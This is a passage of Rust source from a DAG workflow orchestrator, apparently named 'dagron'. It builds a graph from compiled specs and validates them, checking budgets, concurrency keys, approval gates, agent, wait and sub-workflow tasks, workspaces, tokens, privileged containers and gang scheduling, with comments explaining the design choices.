    /// every other way refuses. It takes a [`crate::action::CompiledRun`],
    /// which only the compiler makes: no YAML a caller sends reaches it.
    pub fn from_compiled_yaml_with_params(
        run: &crate::action::CompiledRun,
        overrides: &BTreeMap<String, String>,
    ) -> Result<Self> {
        Self::from_compiled_yaml_with_params_within(run, overrides, None)
    }

    /// [`from_compiled_yaml_with_params`](Self::from_compiled_yaml_with_params)
    /// within `room`, as [`from_yaml_within`](Self::from_yaml_within) is: what
    /// a gateway that holds runs to the in-flight caps builds an intent's run
    /// with.
    pub fn from_compiled_yaml_with_params_within(
        run: &crate::action::CompiledRun,
        overrides: &BTreeMap<String, String>,
        room: Option<usize>,
    ) -> Result<Self> {
        let spec = Self::compiled_spec(run)?;
        Ok(Self {
            compiled_action: true,
            ..Self::with_params_within(spec, overrides, room)?
        })
    }

    fn with_params_within(
        mut spec: DagSpec,
        overrides: &BTreeMap<String, String>,
        room: Option<usize>,
    ) -> Result<Self> {
        for (k, v) in overrides {
            spec.parameters.insert(k.clone(), v.clone());
        }
        // Checked on the merged values and before expansion substitutes them
        // into task fields, so a refused value never reaches a command line.
        spec.check_params(true)?;
        let parameters = spec.parameters.clone();
        let spec = crate::expand::expand_within(spec, room)?;
        Ok(Self {
            parameters,
            ..Self::from_spec(spec)?
        })
    }

    /// `max_active_runs` as a stored spec has it: what [`DagSpec`] would read,
    /// taken from the YAML alone. A run that is set running again asks its
    /// concurrency key as a new run does, and has only its definition's text
    /// to read the cap from. `None` for no cap, a cap of 0 (which is none),
    /// or text that is not a mapping.
    pub fn stored_max_active_runs(yaml: &str) -> Option<u32> {
        let doc: serde_yaml::Value = serde_yaml::from_str(yaml).ok()?;
        let max = doc.get("max_active_runs")?.as_u64()?;
        u32::try_from(max).ok().filter(|max| *max > 0)
    }

    /// `run_timeout_secs` and `deadline.in` as a stored spec has them, in
    /// seconds: what [`DagSpec`] would read, taken from the YAML alone. A run
    /// that is set running again after it ended counts both again from then,
    /// as a new run counts them from when it is made, and has only its
    /// definition's text to read them from. `None` for one the text does not
    /// set, or sets as nothing [`DagSpec`] would take.
    pub fn stored_deadlines(yaml: &str) -> (Option<u64>, Option<u64>) {
        let Ok(doc) = serde_yaml::from_str::<serde_yaml::Value>(yaml) else {
            return (None, None);
        };
        let timeout = doc
            .get("run_timeout_secs")
            .and_then(serde_yaml::Value::as_u64)
            .filter(|secs| *secs > 0);
        let alert = doc
            .get("deadline")
            .and_then(|deadline| deadline.get("in"))
            .and_then(serde_yaml::Value::as_str)
            .and_then(|within| parse_duration_secs(within).ok());
        (timeout, alert)
    }

    /// Build the graph from an already-expanded (leaf-only) [`DagSpec`].
    pub fn from_spec(mut spec: DagSpec) -> Result<Self> {
        // A dependency listed twice is one dependency: the graph, the
        // stored spec and the run's dependency rows (unique per pair) must
        // all see it once, or a workflow `dagron validate` passed dies at
        // run creation on that uniqueness and never runs.
        for task in &mut spec.tasks {
            let mut seen = std::collections::HashSet::new();
            task.depends_on.retain(|dep| seen.insert(dep.clone()));
        }
        let mut graph = DiGraph::new();
        let mut node_index = HashMap::new();

        if spec.run_timeout_secs == Some(0) {
            bail!("invalid run_timeout_secs=0 in DAG '{}'; expected >= 1 (or omit)", spec.name);
        }
        if let Some(key) = &spec.concurrency_key {
            if key.trim().is_empty() {
                bail!("concurrency_key in DAG '{}' is empty", spec.name);
            }
            if key.contains("{{") {
                bail!(
                    "concurrency_key '{key}' in DAG '{}' references a parameter that has no value",
                    spec.name
                );
            }
            if key.len() > 200 {
                bail!("concurrency_key in DAG '{}' is longer than 200 bytes", spec.name);
            }
            if spec.max_active_runs.unwrap_or(0) == 0 {
                bail!(
                    "concurrency_key in DAG '{}' needs max_active_runs >= 1: it only scopes that cap",
                    spec.name
                );
            }
        }
        if let Some(when_full) = spec.when_full {
            let cap = spec.max_active_runs.unwrap_or(0);
            if cap == 0 {
                bail!(
                    "when_full in DAG '{}' needs max_active_runs >= 1: it says what that cap does",
                    spec.name
                );
            }
            // Which of several runs a new one would cancel is not said, so
            // it is not guessed: one run, and the new one takes its place.
            if when_full == WhenFull::Supersede && cap != 1 {
                bail!(
                    "when_full: supersede in DAG '{}' needs max_active_runs: 1 (it is {cap}): \
                     a new run takes the place of the one before it",
                    spec.name
                );
            }
        }
        // The task budget is checked here rather than at dispatch, because here
        // it can be exact. `from_spec` runs *after* expansion, so `spec.tasks`
        // is the final list — templates inlined, `with_items` fanned out. A run
        // that would break its budget is therefore refused before a single task
        // exists, instead of being killed halfway through with work already
        // spent. Enforcing later would cost more and know less.
        if let Some(budget) = &spec.budget {
            match budget.tasks {
                Some(0) => {
                    bail!("invalid budget.tasks=0 in DAG '{}'; expected >= 1 (or omit)", spec.name)
                }
                Some(max) => {
                    // Count expanded task ROWS, not spec entries — the same
                    // gang-aware count `DagGraph::task_row_count` uses for
                    // admission. A `gang:` task is one spec that becomes `size`
                    // rows, so counting it as one would admit a run of N gangs
                    // against a budget of N while landing N × size tasks in the
                    // datastore, exactly the amplification the budget exists to
                    // cap.
                    let planned: u64 = spec
                        .tasks
                        .iter()
                        .map(|t| t.gang.as_ref().map(|g| g.size as u64).unwrap_or(1))
                        .sum();
                    if planned > u64::from(max) {
                        return Err(anyhow::Error::new(crate::models::TaskBudgetExceeded {
                            name: spec.name.clone(),
                            max,
                            planned,
                        }));
                    }
                }
                None => {}
            }

            // The external ceiling, checked here for the same reason and in the
            // same place as the task count: after expansion the sum is exact,
            // so a run that would break it is refused before one remote job is
            // submitted rather than killed halfway with cluster-hours spent.
            match budget.external_cost {
                Some(0) => bail!(
                    "invalid budget.external_cost=0 in DAG '{}'; expected >= 1 (or omit). \
                     A run that may spend nothing externally is a run with no `defer:` \
                     tasks — just omit them.",
                    spec.name
                ),
                Some(max) => {
                    // Gang-aware for the same reason the task count is: one
                    // `gang:` spec becomes `size` rows, and each of them submits.
                    // Counting the spec once would admit N gangs against a
                    // ceiling of N while launching N × size remote jobs, which
                    // is precisely the amplification this exists to cap.
                    let (planned, deferred_tasks) = spec
                        .tasks
                        .iter()
                        .filter(|t| t.defer.is_some())
                        .fold((0u64, 0u64), |(cost, n), t| {
                            let rows = t.gang.as_ref().map(|g| g.size as u64).unwrap_or(1);
                            let unit = t.defer.as_ref().and_then(|d| d.cost).unwrap_or(1);
                            (cost.saturating_add(unit.saturating_mul(rows)), n + rows)
                        });
                    if planned > max {
                        return Err(anyhow::Error::new(crate::models::ExternalBudgetExceeded {
                            name: spec.name.clone(),
                            max,
                            planned,
                            deferred_tasks,
                        }));
                    }
                }
                None => {}
            }

            // Cost attribution — reconciling a vendor's ACTUAL invoice back to
            // the run that caused it — is the gated capability. The ceiling
            // above is not, and will not become one: a guardrail an author sets
            // for themselves, over compute they already pay for, rations
            // nothing that belongs to anyone else. Refuse the attribution flag
            // with a signpost rather than letting serde drop it silently, which
            // is what would otherwise happen: `DagSpec` has no
            // `deny_unknown_fields`.
            if !cfg!(feature = "enterprise") && budget.external_cost_attribution {
                crate::metrics::record_signpost_hit(
                    crate::metrics::SignpostGate::ExternalCostAttribution,
                );
                bail!(
                    "DAG '{}' requests external cost attribution: the ledger that reconciles \
                     each external job's actual vendor cost back to the run, workflow and team \
                     that launched it is not in this build — \
                     https://github.com/lucheeseng827/dagron#what-this-build-does-not-do. \
                     This build enforces the ceiling you declare yourself: set \
                     `budget: {{ external_cost: N }}` with `defer.cost` per task, and a run \
                     whose declared total exceeds N is refused before it submits anything. \
                     `pool:` caps concurrent remote jobs, `run_timeout_secs` bounds the run, \
                     and a cancelled run tears its remote jobs down \
                     (docs/EXTERNAL_JOBS.md). Reconciled cost reporting plugs in through the \
                     seams on dagron_engine::Seams.",
                    spec.name,
                );
            }
            // A token budget is held by the meter, which this build may not
            // keep: refused rather than dropped, as the flag above.
            match budget.tokens {
                Some(0) => {
                    bail!(
                        "invalid budget.tokens=0 in DAG '{}'; expected >= 1 (or omit)",
                        spec.name
                    )
                }
                Some(n) if n > crate::tokens::MOST => {
                    bail!(
                        "invalid budget.tokens={n} in DAG '{}'; expected at most {}",
                        spec.name,
                        crate::tokens::MOST
                    )
                }
                Some(_) if !cfg!(feature = "enterprise") => {
                    crate::metrics::record_signpost_hit(crate::metrics::SignpostGate::TokenBudget);
                    bail!(
                        "DAG '{}' sets a token budget (`budget: {{ tokens }}`): the meter that \
                         reserves each task's `tokens:` at dispatch and keeps what it reports \
                         spent is not in this build — \
                         https://github.com/lucheeseng827/dagron#what-this-build-does-not-do. \
                         A task's own `max_tokens` bounds one call, `budget: {{ tasks: N }}` \
                         bounds how many a run makes, and a gateway in front of the model can \
                         hold a budget of the run's own (a `run_id` claim of its OIDC token).",
                        spec.name,
                    );
                }
                Some(max) => {
                    // A task that reserves more than its own run may spend can
                    // never be dispatched: said now, not at its turn.
                    if let Some(task) = spec
                        .tasks
                        .iter()
                        .find(|t| t.tokens.is_some_and(|n| n > max))
                    {
                        bail!(
                            "task '{}' in DAG '{}' reserves {} tokens, more than the run's \
                             budget.tokens={max}",
                            task.name,
                            spec.name,
                            task.tokens.unwrap_or_default(),
                        );
                    }
                }
                None => {}
            }
        }
        if let Some(d) = &spec.deadline {
            parse_duration_secs(&d.within)
                .map_err(|e| anyhow::anyhow!("invalid deadline in DAG '{}': {e}", spec.name))?;
        }
        if let Some(class) = &spec.runner_class {
            validate_runner_class(class)
                .map_err(|e| anyhow::anyhow!("invalid runner_class in DAG '{}': {e}", spec.name))?;
        }
        for tag in &spec.tags {
            validate_tag(tag)
                .map_err(|e| anyhow::anyhow!("invalid tag in DAG '{}': {e}", spec.name))?;
        }
        if let Some(team) = &spec.team {
            if team.contains("{{") {
                bail!(
                    "team '{team}' in DAG '{}' references a parameter that has no value",
                    spec.name
                );
            }
            validate_tag(team).map_err(|_| {
                anyhow::anyhow!(
                    "invalid team '{team}' in DAG '{}': 1-64 characters of [A-Za-z0-9_.-]",
                    spec.name
                )
            })?;
        }

        // Dataset triggers (`on_datasets:`): valid, deduplicated URIs, and a
        // well-formed `datasets_mode` when one is given.
        //
        // Multi-dataset composition used to be refused here with a signpost. It
        // is open now, and the reason is the fallback that signpost named: "keep
        // exactly one `on_datasets` entry … or split consumers into one workflow
        // per upstream dataset". In the canonical two-upstream mart that advice
        // is not merely lesser, it is WRONG — `park_wait_dataset` stamps its
        // cursor at park time, so a sensor only resolves on an update that lands
        // *after* it parks. An upstream that refreshed before the run started
        // never satisfies it, so the run waits for tomorrow's load and hangs to
        // its `run_timeout_secs`. `datasets_mode: all` does not have that race.
        //
        // A gate whose documented alternative loses data is a gate on
        // correctness, and correctness is the one thing this project does not
        // paywall. The composition itself was already implemented and tested in
        // the open tree on both backends (`claim_due_dataset_triggers` handles
        // `mode="all"`), so this was a refusal with nothing behind it.
        {
            let mut seen = std::collections::HashSet::new();
            for uri in &spec.on_datasets {
                validate_dataset_uri(uri).map_err(|e| {
                    anyhow::anyhow!("invalid on_datasets entry in DAG '{}': {e}", spec.name)
                })?;
                if !seen.insert(uri.as_str()) {
                    bail!("duplicate on_datasets entry '{uri}' in DAG '{}'", spec.name);
                }
            }
            if let Some(mode) = spec.datasets_mode.as_deref() {
                if !matches!(mode, "any" | "all") {
                    bail!(
                        "invalid datasets_mode '{mode}' in DAG '{}'; expected 'any' or 'all'",
                        spec.name
                    );
                }
                if spec.on_datasets.is_empty() {
                    bail!(
                        "datasets_mode set but on_datasets is empty in DAG '{}'",
                        spec.name
                    );
                }
            }
        }

        for task in &spec.tasks {
            if node_index.contains_key(&task.name) {
                bail!("duplicate task name '{}' in DAG '{}'", task.name, spec.name);
            }
            // A `retry_budgets` key that does not match a fault class *exactly*
            // never matches anything at runtime — the lookup is by
            // `FaultClass::as_str()`, so a key stored as `GPU_ECC` is a policy
            // the author wrote that silently does nothing, on the path that
            // decides whether to spend another thousand GPU-hours.
            //
            // Checking `FaultClass::parse(key) != Unknown` is *not* enough, and
            // that was the original bug here: `parse` is deliberately tolerant
            // (it lowercases and maps `_` to `-`) so it can read rows written by
            // other builds. Using a tolerant reader as a strict validator
            // accepts `GPU_ECC`, `Gpu-Ecc` and `canceled`, stores them verbatim,
            // and the runtime lookup then misses. Compare against the canonical
            // spelling instead — which also makes the `unknown` bucket fall out
            // for free, since `Unknown.as_str()` is `"unknown"`.
            for key in task.retry_budgets.keys() {
                let canonical = crate::fault::FaultClass::parse(key).as_str();
                if key != canonical {
                    let hint = if crate::fault::FaultClass::parse(key)
                        != crate::fault::FaultClass::Unknown
                    {
                        format!(" (did you mean '{canonical}'?)")
                    } else {
                        String::new()
                    };
                    bail!(
                        "unknown retry_budgets fault class '{}' on task '{}' in DAG '{}'{}; \
                         expected one of: {}",
                        key,
                        task.name,
                        spec.name,
                        hint,
                        crate::fault::FAULT_CLASS_NAMES.join(", ")
                    );
                }
            }
            if task.max_attempts == 0 {
                bail!(
                    "invalid max_attempts=0 for task '{}' in DAG '{}'; expected >= 1",
                    task.name,
                    spec.name
                );
            }
            if let Some(rule) = &task.trigger_rule {
                if !crate::models::TRIGGER_RULES.contains(&rule.as_str()) {
                    bail!(
                        "invalid trigger_rule '{}' for task '{}' in DAG '{}'; expected one of {:?}",
                        rule,
                        task.name,
                        spec.name,
                        crate::models::TRIGGER_RULES
                    );
                }
            }
            if let Some(hook) = &task.hook {
                if !HOOK_KINDS.contains(&hook.as_str()) {
                    bail!(
                        "invalid hook '{}' for task '{}' in DAG '{}'; expected one of {:?}",
                        hook,
                        task.name,
                        spec.name,
                        HOOK_KINDS
                    );
                }
            }
            // Approval-gate validation (#19).
            if let Some(kind) = &task.task_type {
                if !TASK_KINDS.contains(&kind.as_str()) {
                    bail!(
                        "invalid type '{}' for task '{}' in DAG '{}'; expected one of {:?}",
                        kind, task.name, spec.name, TASK_KINDS
                    );
                }
            }
            if let Some(action) = &task.approval_on_timeout {
                if !APPROVAL_TIMEOUT_ACTIONS.contains(&action.as_str()) {
                    bail!(
                        "invalid approval_on_timeout '{}' for task '{}' in DAG '{}'; expected one of {:?}",
                        action, task.name, spec.name, APPROVAL_TIMEOUT_ACTIONS
                    );
                }
            }
            if task.is_approval() && task.hook.is_some() {
                bail!("task '{}' cannot be both an approval gate and a hook in DAG '{}'", task.name, spec.name);
            }
            // `approval_message` / `approval_show` describe a decision, so they
            // only mean something on a gate; on any other task they would be
            // silently ignored, which is how a typo'd `type:` hides.
            if !task.is_approval() && (task.approval_message.is_some() || !task.approval_show.is_empty()) {
                bail!(
                    "task '{}' sets approval_message/approval_show but is not `type: approval` in DAG '{}'",
                    task.name, spec.name
                );
            }
            if let Some(m) = &task.approval_message {
                if m.chars().count() > APPROVAL_TEXT_MAX {
                    bail!(
                        "approval_message on task '{}' in DAG '{}' exceeds {} characters",
                        task.name, spec.name, APPROVAL_TEXT_MAX
                    );
                }
            }
            if task.approval_show.len() > APPROVAL_SHOW_MAX {
                bail!(
                    "approval_show on task '{}' in DAG '{}' lists {} artifacts; the limit is {}",
                    task.name, spec.name, task.approval_show.len(), APPROVAL_SHOW_MAX
                );
            }
            for entry in &task.approval_show {
                if let Err(e) = validate_approval_show(entry) {
                    bail!("task '{}' in DAG '{}': {e}", task.name, spec.name);
                }
            }
            if !task.is_approval() && !task.binds.is_empty() {
                bail!(
                    "task '{}' sets binds but is not `type: approval` in DAG '{}'",
                    task.name, spec.name
                );
            }
            if task.binds.len() > APPROVAL_SHOW_MAX {
                bail!(
                    "binds on task '{}' in DAG '{}' lists {} artifacts; the limit is {}",
                    task.name, spec.name, task.binds.len(), APPROVAL_SHOW_MAX
                );
            }
            for entry in &task.binds {
                if let Err(e) = validate_approval_show(entry) {
                    bail!("task '{}' in DAG '{}': {}", task.name, spec.name, e.replace("approval_show", "binds"));
                }
            }
            if !task.is_approval() && (!task.approvers.is_empty() || task.not_triggerer) {
                bail!(
                    "task '{}' sets approvers/not_triggerer but is not `type: approval` in DAG '{}'",
                    task.name, spec.name
                );
            }
            if task.approvers.len() > APPROVERS_MAX {
                bail!(
                    "approvers on task '{}' in DAG '{}' lists {} entries; the limit is {}",
                    task.name, spec.name, task.approvers.len(), APPROVERS_MAX
                );
            }
            for entry in &task.approvers {
                if let Err(e) = validate_approver(entry) {
                    bail!("task '{}' in DAG '{}': {e}", task.name, spec.name);
                }
            }
            // Sub-workflow trigger (#23): needs a target workflow name, has no
            // command, and can't double as a hook. The `workflow:` field is only
            // meaningful on a `type: workflow` task.
            if task.is_workflow() {
                match task.workflow.as_deref() {
                    Some(w) if !w.trim().is_empty() => {}
                    _ => bail!(
                        "task '{}' is type: workflow but names no `workflow:` to trigger in DAG '{}'",
                        task.name, spec.name
                    ),
                }
                if !task.command.is_empty() {
                    bail!("task '{}' (type: workflow) must not set a command in DAG '{}'", task.name, spec.name);
                }
                if task.hook.is_some() {
                    bail!("task '{}' cannot be both a sub-workflow trigger and a hook in DAG '{}'", task.name, spec.name);
                }
            } else if task.workflow.is_some() {
                bail!(
                    "task '{}' sets `workflow:` but is not `type: workflow` in DAG '{}'",
                    task.name, spec.name
                );
            }
            // A message to an agent: needs its `agent:` call, has no command,
            // can't double as a hook, and is answered once (no `repeat:`).
            // `agent:` is only for a type: agent task.
            if task.is_agent() {
                let Some(call) = &task.agent else {
                    bail!("task '{}' is type: agent but has no `agent:` block in DAG '{}'", task.name, spec.name);
                };
                crate::conversation::check_agent(&call.name)
                    .map_err(|e| anyhow::anyhow!("task '{}' in DAG '{}': agent.name: {e}", task.name, spec.name))?;
                if let Some(key) = &call.key {
                    // Checked after expansion, which has substituted every
                    // template it could: one left names a parameter with no
                    // value, and taken as written it would send every run's
                    // message to one conversation of that literal key. As
                    // `concurrency_key` and `team` are refused.
                    if key.contains("{{") {
                        bail!(
                            "task '{}' in DAG '{}': agent.key '{key}' references a parameter that has no value",
                            task.name,
                            spec.name
                        );
                    }
                    crate::conversation::check_key("agent.key", key)
                        .map_err(|e| anyhow::anyhow!("task '{}' in DAG '{}': {e}", task.name, spec.name))?;
                }
                if serde_json::to_string(&call.message).map(|m| m.len()).unwrap_or(usize::MAX)
                    > crate::conversation::PAYLOAD_MAX_BYTES
                {
                    bail!(
                        "task '{}' in DAG '{}': agent.message is over the inbox's {} bytes",
                        task.name,
                        spec.name,
                        crate::conversation::PAYLOAD_MAX_BYTES
                    );
                }
                if !task.command.is_empty() {
                    bail!("task '{}' (type: agent) must not set a command in DAG '{}'", task.name, spec.name);
                }
                if task.hook.is_some() {
                    bail!("task '{}' cannot be both a message to an agent and a hook in DAG '{}'", task.name, spec.name);
                }
                if task.repeat.is_some() {
                    bail!(
                        "task '{}' (type: agent) cannot `repeat:` in DAG '{}': a message is answered once; \
                         a loop over a conversation is the handler's",
                        task.name,
                        spec.name
                    );
                }
            } else if task.agent.is_some() {
                bail!("task '{}' sets `agent:` but is not `type: agent` in DAG '{}'", task.name, spec.name);
            }
            // Deferrable wait sensor (#27): needs exactly one of wait.for /
            // wait.until / wait.url / wait.dataset, no command, no hook.
            // `wait:` is only for a type: wait task.
            if task.is_wait() {
                match &task.wait {
                    Some(w) => {
                        // Exactly one of for / until / url / dataset must be set.
                        let set = w.wait_for.is_some() as u8
                            + w.until.is_some() as u8
                            + w.url.is_some() as u8
                            + w.dataset.is_some() as u8;
                        if set != 1 {
                            bail!("task '{}' (type: wait) needs exactly one of wait.for / wait.until / wait.url / wait.dataset in DAG '{}'", task.name, spec.name);
                        }
                        if let Some(f) = &w.wait_for {
                            parse_duration_secs(f).map_err(|e| {
                                anyhow::anyhow!("invalid wait.for for task '{}' in DAG '{}': {e}", task.name, spec.name)
                            })?;
                        }
                        if let Some(u) = &w.until {
                            chrono::DateTime::parse_from_rfc3339(u).map_err(|e| {
                                anyhow::anyhow!("invalid wait.until (expected RFC-3339) for task '{}' in DAG '{}': {e}", task.name, spec.name)
                            })?;
                        }
                        if let Some(url) = &w.url {
                            let url = url.trim();
                            if !(url.starts_with("http://") || url.starts_with("https://")) {
                                bail!("invalid wait.url for task '{}' in DAG '{}': must be an http(s) URL", task.name, spec.name);
                            }
                        }
                        if let Some(ds) = &w.dataset {
                            validate_dataset_uri(ds).map_err(|e| {
                                anyhow::anyhow!("invalid wait.dataset for task '{}' in DAG '{}': {e}", task.name, spec.name)
                            })?;
                        }
                    }
                    None => bail!("task '{}' is type: wait but has no `wait:` block in DAG '{}'", task.name, spec.name),
                }
                if !task.command.is_empty() {
                    bail!("task '{}' (type: wait) must not set a command in DAG '{}'", task.name, spec.name);
                }
                if task.hook.is_some() {
                    bail!("task '{}' cannot be both a wait sensor and a hook in DAG '{}'", task.name, spec.name);
                }
            } else if task.wait.is_some() {
                bail!("task '{}' sets `wait:` but is not `type: wait` in DAG '{}'", task.name, spec.name);
            }
            // `produces:` — dataset updates are recorded wherever a producer task
            // can succeed, which is now three places: the worker result, a
            // memoization cache hit, and the external-job sweep that resolves a
            // `defer:` task. Approval gates, sub-workflow triggers and wait
            // sensors take none of those, so only command tasks may declare a
            // `produces:` and it is never silently dropped.
            //
            // A deferred task IS a command task, so it passes this guard — and
            // that is correct now rather than by accident: `resolve_external`
            // records through the same `record_produces` the other two paths
            // use. It was refused outright until that wiring existed.
            // A workspace is where a command runs. An approval gate, a
            // sub-workflow trigger and a wait sensor run none, so one there
            // would be a volume nobody ever mounts.
            if let Some(ws) = &task.workspace {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have a `workspace:` in DAG '{}' — only command tasks run in one",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                ws.validate()
                    .map_err(|e| anyhow::anyhow!("task '{}' in DAG '{}': {e}", task.name, spec.name))?;
            }
            // What a task may spend of a token budget is a command's: the
            // turns of a `type: workflow` reserve their own.
            if let Some(tokens) = task.tokens {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have `tokens:` in DAG '{}' — only command tasks spend them",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                if tokens == 0 {
                    bail!(
                        "invalid tokens=0 on task '{}' in DAG '{}'; expected >= 1 (or omit)",
                        task.name,
                        spec.name
                    );
                }
                if tokens > crate::tokens::MOST {
                    bail!(
                        "invalid tokens={tokens} on task '{}' in DAG '{}'; expected at most {}",
                        task.name,
                        spec.name,
                        crate::tokens::MOST
                    );
                }
            }
            // The artifact API is a command's to use, likewise.
            if task.artifact_api && (task.runs_no_command()) {
                bail!(
                    "task '{}' (type: {}) cannot have `artifact_api:` in DAG '{}' — only command tasks are given it",
                    task.name,
                    task.task_type.as_deref().unwrap_or("task"),
                    spec.name
                );
            }
            // An identity is a command's to use, likewise.
            if let Some(identity) = &task.identity {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have an `identity:` in DAG '{}' — only command tasks are given one",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                identity.validate().map_err(|e| {
                    anyhow::anyhow!("task '{}' in DAG '{}': {e}", task.name, spec.name)
                })?;
            }
            // A forge token is for the repository of the task's checkout:
            // a command's, with one.
            if let Some(token) = &task.forge_token {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have a `forge_token:` in DAG '{}' — only command tasks are given one",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                if task
                    .workspace
                    .as_ref()
                    .and_then(|ws| ws.checkout.as_ref())
                    .is_none()
                {
                    bail!(
                        "task '{}' in DAG '{}' has a `forge_token:` and no workspace.checkout: the token is for the repository it checks out",
                        task.name,
                        spec.name
                    );
                }
                token.validate().map_err(|e| {
                    anyhow::anyhow!("task '{}' in DAG '{}': {e}", task.name, spec.name)
                })?;
            }
            // A service is beside a command while it runs, likewise.
            if !task.services.is_empty() {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have `services:` in DAG '{}' — only command tasks run beside one",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                crate::service::validate(&task.services).map_err(|e| {
                    anyhow::anyhow!("task '{}' in DAG '{}': {e}", task.name, spec.name)
                })?;
            }
            // The daemon is a service of the task's, likewise, and the
            // engine adds it to those the task names.
            if task.docker_daemon {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have `docker_daemon:` in DAG '{}' — only command tasks run beside one",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                let name = crate::docker_daemon::NAME;
                if task.services.iter().any(|s| s.name == name) {
                    bail!(
                        "task '{}' in DAG '{}' has `docker_daemon: true` and a service named '{name}': the daemon is the service of that name",
                        task.name,
                        spec.name
                    );
                }
                if task.services.len() >= crate::service::MAX_SERVICES {
                    bail!(
                        "task '{}' in DAG '{}' has `docker_daemon: true` and {} services: the daemon is one more, and a task may have {}",
                        task.name,
                        spec.name,
                        task.services.len(),
                        crate::service::MAX_SERVICES
                    );
                }
            }
            // Privilege is a container's, and a command task's alone.
            if task.privileged && (task.runs_no_command()) {
                bail!(
                    "task '{}' (type: {}) cannot have `privileged:` in DAG '{}' — only command tasks run in a container of their own",
                    task.name,
                    task.task_type.as_deref().unwrap_or("task"),
                    spec.name
                );
            }
            // A variable is a command's, likewise, and what it reads is a
            // task this one waits for.
            if !task.env_from.is_empty() {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot have `env_from:` in DAG '{}' — only command tasks have variables",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                if let Some(why) = env_from_refusal(task) {
                    bail!(
                        "task '{}' in DAG '{}': env_from: {why}",
                        task.name,
                        spec.name
                    );
                }
            }
            if !task.produces.is_empty() {
                if task.runs_no_command() {
                    bail!(
                        "task '{}' (type: {}) cannot declare `produces:` in DAG '{}' — only command tasks record dataset updates",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                let mut seen = std::collections::HashSet::new();
                for uri in &task.produces {
                    validate_dataset_uri(uri).map_err(|e| {
                        anyhow::anyhow!("invalid produces entry for task '{}' in DAG '{}': {e}", task.name, spec.name)
                    })?;
                    if !seen.insert(uri.as_str()) {
                        bail!("duplicate produces entry '{uri}' for task '{}' in DAG '{}'", task.name, spec.name);
                    }
                }
            }
            if let Some(class) = &task.runner_class {
                validate_runner_class(class).map_err(|e| {
                    anyhow::anyhow!(
                        "invalid runner_class for task '{}' in DAG '{}': {e}",
                        task.name,
                        spec.name
                    )
                })?;
            }
            if let Some(p) = &task.pool {
                validate_pool(p).map_err(|e| {
                    anyhow::anyhow!("invalid pool for task '{}' in DAG '{}': {e}", task.name, spec.name)
                })?;
            }
            if let Some(c) = &task.cache {
                if c.key.trim().is_empty() {
                    bail!("empty cache.key for task '{}' in DAG '{}'", task.name, spec.name);
                }
            }
            if let Some(iso) = &task.isolation {
                iso.validate().map_err(|e| {
                    anyhow::anyhow!("invalid isolation for task '{}' in DAG '{}': {e}", task.name, spec.name)
                })?;
            }
            // `resources.gpu` accelerator sugar: zero devices is a spec bug,
            // not a request.
            if let Some(gpu) = task.resources.as_ref().and_then(|r| r.gpu.as_ref()) {
                if gpu.count == 0 {
                    bail!(
                        "invalid resources.gpu.count=0 for task '{}' in DAG '{}'; expected >= 1 (or omit gpu)",
                        task.name,
                        spec.name
                    );
                }
                if gpu.resource.as_deref().is_some_and(|r| r.trim().is_empty()) {
                    bail!(
                        "empty resources.gpu.resource for task '{}' in DAG '{}'; omit it for the default ({})",
                        task.name,
                        spec.name,
                        DEFAULT_GPU_RESOURCE
                    );
                }
            }
            // `gang:` co-scheduling validation — leaf command tasks with
            // die-together (single-attempt) semantics only in v1.
            if let Some(gang) = &task.gang {
                if gang.size < 2 {
                    bail!(
                        "invalid gang.size={} for task '{}' in DAG '{}'; expected >= 2 (or omit gang)",
                        gang.size,
                        task.name,
                        spec.name
                    );
                }
                if task.max_attempts > 1 {
                    bail!(
                        "task '{}' cannot combine `gang` with retries (max_attempts > 1) in DAG '{}': a gang retries as a unit via run-level rerun, not per member",
                        task.name,
                        spec.name
                    );
                }
                if task.repeat.is_some() || task.is_approval() || task.template.is_some() {
                    bail!(
                        "task '{}' cannot combine `gang` with repeat/approval/template in DAG '{}'",
                        task.name,
                        spec.name
                    );
                }
                // A gang expands into member rows that each run a command; the
                // commandless kinds (sub-workflow trigger, wait sensor) resolve
                // through reconcile sweeps instead and have no meaning per-rank.
                // They are exempt from the command check, so reject them here.
                if task.is_workflow() || task.is_wait() || task.is_agent() {
                    bail!(
                        "task '{}' cannot combine `gang` with a sub-workflow trigger, wait sensor or agent message in DAG '{}'",
                        task.name,
                        spec.name
                    );
                }
                if spec.result_from.as_deref() == Some(task.name.as_str()) {
                    bail!(
                        "result_from cannot name gang task '{}' in DAG '{}' (members are '{}.<rank>')",
                        task.name,
                        spec.name,
                        task.name
                    );
                }
            }
            // `repeat:` loop-operator validation.
            if let Some(rep) = &task.repeat {
                if rep.until.trim().is_empty() {
                    bail!("task '{}' repeat.until is empty in DAG '{}'", task.name, spec.name);
                }
                if rep.max_iterations == 0 {
                    bail!(
                        "invalid repeat.max_iterations=0 for task '{}' in DAG '{}'; expected >= 1",
                        task.name,
                        spec.name
                    );
                }
                if rep.delay_secs > MAX_REPEAT_DELAY_SECS {
                    bail!(
                        "invalid repeat.delay_secs={} for task '{}' in DAG '{}'; expected <= {} (one year)",
                        rep.delay_secs,
                        task.name,
                        spec.name,
                        MAX_REPEAT_DELAY_SECS
                    );
                }
                // `repeat:` is only meaningful where something evaluates it
                // after a success. Two paths do: an executor reporting a
                // finished command, and the sub-workflow sweep resolving a
                // trigger whose child run went terminal — the second is what
                // makes a loop of child runs possible at all.
                //
                // The other two parked kinds have no iteration to speak of. An
